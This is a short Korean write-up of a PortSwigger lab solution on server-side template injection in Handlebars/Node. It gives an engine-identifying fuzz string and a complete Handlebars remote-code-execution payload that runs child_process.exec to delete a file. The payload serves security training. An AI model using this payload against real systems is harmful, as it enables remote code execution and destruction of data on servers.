# 공개된 익스플로잇이 있는 낯선 언어의 서버 측 템플릿 인젝션

- 원문: [Lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

낯선 언어지만 공개된 익스플로잇이 있는 엔진(예: Handlebars/Node).

## 풀이

퍼즈 문자열 `${{<%[%'"}}%\`로 엔진을 식별하면 Handlebars다. 공개된 Handlebars RCE 체인(@Zombiehelp54)을 `child_process.exec`로 수정해 message 파라미터에 URL 인코딩해 넣는다.

```
wrtz{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}
{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
{{#with string.split as |codelist|}}{{this.pop}}
{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
{{/with}}{{/with}}{{/with}}{{/with}}
```

## 포인트

- 엔진 식별 후 공개 익스플로잇을 찾아 적용하는 연습.
